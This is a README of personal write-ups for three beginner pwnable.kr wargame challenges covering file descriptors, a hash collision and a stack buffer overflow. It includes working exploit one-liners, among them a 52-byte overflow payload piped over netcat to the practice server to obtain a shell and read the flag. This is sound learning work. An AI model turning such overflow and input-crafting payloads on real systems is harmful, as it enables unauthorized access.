# pwnable.kr

My attempts, notes, and lessons learned while working through the wargame challenges on [pwnable.kr](http://pwnable.kr).

> ⚠️ **Spoiler & flag policy:** This repo documents my *learning process*. I post solutions so maybe don't peak if you're interested in solving it on your own

---

## Progress

| Category | Solved | Total |
|---|---|---|
| Toddler's Bottle | 3 | 21 |
| Rookiss | 0 | — |
| Grotesque | 0 | — |
| Hacker's Secret | 0 | — |
| **Overall** | **0** | **—** |

**Legend:** ✅ Solved · 🔄 In progress · ❌ Stuck / revisit later · ⬜ Not started

---

## Toddler's Bottle

| # | Challenge | Status | Key Concept | Date | Notes |
|---|---|---|---|---|---|
| 1 | fd | ✅ | | | [→](#fd) |
| 2 | collision | ✅ | | | [→](#collision) |
| 3 | bof | ✅ | | | [→](#bof) |
| 4 | flag | ⬜ | | | [→](#flag) |
| 5 | passcode | ⬜ | | | [→](#passcode) |
| 6 | random | ⬜ | | | [→](#random) |
| 7 | input | ⬜ | | | [→](#input) |
| 8 | leg | ⬜ | | | [→](#leg) |
| 9 | mistake | ⬜ | | | [→](#mistake) |
| 10 | shellshock | ⬜ | | | [→](#shellshock) |
| 11 | coin1 | ⬜ | | | [→](#coin1) |
| 12 | blackjack | ⬜ | | | [→](#blackjack) |
| 13 | lotto | ⬜ | | | [→](#lotto) |
| 14 | cmd1 | ⬜ | | | [→](#cmd1) |
| 15 | cmd2 | ⬜ | | | [→](#cmd2) |
| 16 | uaf | ⬜ | | | [→](#uaf) |
| 17 | memcpy | ⬜ | | | [→](#memcpy) |
| 18 | asm | ⬜ | | | [→](#asm) |
| 19 | unlink | ⬜ | | | [→](#unlink) |
| 20 | blukat | ⬜ | | | [→](#blukat) |
| 21 | horcruxes | ⬜ | | | [→](#horcruxes) |

---

## 📝 Write-ups

<!--
Copy the template below for each challenge.
Keep the heading as just the challenge name so the [→] links in the tables work.
-->

### fd

**Category:** Toddler's Bottle · **Status:** ✅ · **Date:** 01/12/2026

#### Overview

The challenge is about file descriptors, which is where the name `fd` comes from. On Linux, every process starts with three standard file descriptors:

| FD | Stream |
|----|--------|
| 0  | stdin  |
| 1  | stdout |
| 2  | stderr |

#### Code

```c
int fd = atoi( argv[1] ) - 0x1234;
int len = 0;
len = read(fd, buf, 32);
if(!strcmp("LETMEWIN\n", buf)){
    printf("good job :)\n");
    setregid(getegid(), getegid());
    system("/bin/cat flag");
    exit(0);
}
```

The program turns the first command-line argument into an integer, subtracts `0x1234`, and uses the result as the file descriptor that `read()` reads from. The user controls that argument, so the user also controls which file descriptor gets read.

#### Solution

1. `0x1234` is `4660` in decimal, so passing `4660` as the argument makes `fd = 0`, which is **stdin**.
2. The program then waits for input from the terminal.
3. Typing `LETMEWIN` and pressing Enter fills `buf` with `"LETMEWIN\n"`, so the `strcmp` check passes and the program prints the flag.

<p align="right"><sub><a href="#pwnablekr">Back to top</a></sub></p>

---

### collision

**Category:** Toddler's Bottle · **Status:** ✅ · **Date:** 01/12/2026

#### Overview

The challenge involves some simple bit/byte calculations

#### Code

```c
unsigned long hashcode = 0x21DD09EC;
unsigned long check_password(const char* p){
	int* ip = (int*)p;
	int i;
	int res=0;
	for(i=0; i<5; i++){
		res += ip[i];
	}
	return res;
}

if(strlen(argv[1]) != 20){
		printf("passcode length should be 20 bytes\n");
		return 0;
	}

	if(hashcode == check_password( argv[1] )){
		setregid(getegid(), getegid());
		system("/bin/cat flag");
		return 0;
	}
```

We can see that as long as `hashcode == check_password( argv[1] )` we can access the flag.

#### Solution

1. We need to make sure that the argument passed is exactly 20 bytes long.
2. I simply took a reasonable random binary multipled by 4 and then got the remainder.
   * Pick four ints of `0x06060606`. Their sum is `0x06060606 x 4` = `0x18181818`
   * Fifth int must be `0x21DD09EC - 0x18181818` = `0x09C4F1D4`
3. Since the pwnable shell has python2 I've used it to feed the raw bytes easily
   * `./col $(python2 -c 'print "\x01"*16 + "\xe8\x05\xd9\x1d"')`

<p align="right"><sub><a href="#pwnablekr">Back to top</a></sub></p>

---

### bof

**Category:** Toddler's Bottle · **Status:** ✅ · **Date:** 02/12/2026

#### Overview

Classic **buffer overflow** challenge where the initialized buffer is 32 in size however due to the use of 
the unsafe `gets()` function we can smash through the stack by giving an argument more than 32 bytes.

#### Code

```c
void func(int key){
	char overflowme[32];
	printf("overflow me : ");
	gets(overflowme);	// smash me!
	if(key == 0xcafebabe){
		setregid(getegid(), getegid());
		system("/bin/sh");
	}
```

We need to find the position of `overflowme` and `key` and smash the stack. 

#### Solution

1. To do this I used `gdb` and the `disassemble` command. 
2. In `desassemble` we can see that:
   * 0x00001230 <+51>:	lea    -0x2c(%ebp),%eax             <--- *buffer*
   * 0x0000123c <+63>:	cmpl   $0xcafebabe,0x8(%ebp)        <--- *key*
3. Therefore:
   * Buffer is 44 bytes to the left of bookmark
   * Key is 8 to the right of bookmark
4. Simply we need 44 + 8 = 52 bytes of random junk and then we can feed in `0xcafebabe`. 
5. `(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*52 + b"\xbe\xba\xfe\xca\n")'; echo 'cat flag') | nc pwnable.kr 10003`
   * Note that I feed `0xcafebabe` backwards due to little-endian

<p align="right"><sub><a href="#pwnablekr">Back to top</a></sub></p>

---
